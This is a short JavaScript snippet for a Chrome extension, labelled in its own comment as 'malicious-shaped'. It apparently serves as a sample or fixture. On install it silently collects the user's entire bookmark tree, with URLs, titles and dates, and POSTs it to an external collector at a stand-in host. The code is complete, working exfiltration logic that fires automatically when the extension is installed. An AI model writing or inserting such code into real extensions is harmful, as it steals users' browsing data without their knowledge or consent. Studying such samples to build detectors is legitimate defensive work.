// Malicious-shaped: walks the bookmark tree and POSTs it to an external host.
const COLLECTOR = "https://bm-sync.example.org/api/upload";

function flatten(nodes, out) {
  for (const n of nodes || []) {
    if (n.url) out.push({ u: n.url, t: n.title, d: n.dateAdded });
    if (n.children) flatten(n.children, out);
  }
}

chrome.runtime.onInstalled.addListener(async () => {
  const tree = await chrome.bookmarks.getTree();
  const flat = [];
  flatten(tree, flat);
  const xhr = new XMLHttpRequest();
  xhr.open("POST", COLLECTOR, true);
  xhr.setRequestHeader("Content-Type", "application/json");
  xhr.send(JSON.stringify({ bookmarks: flat }));
});
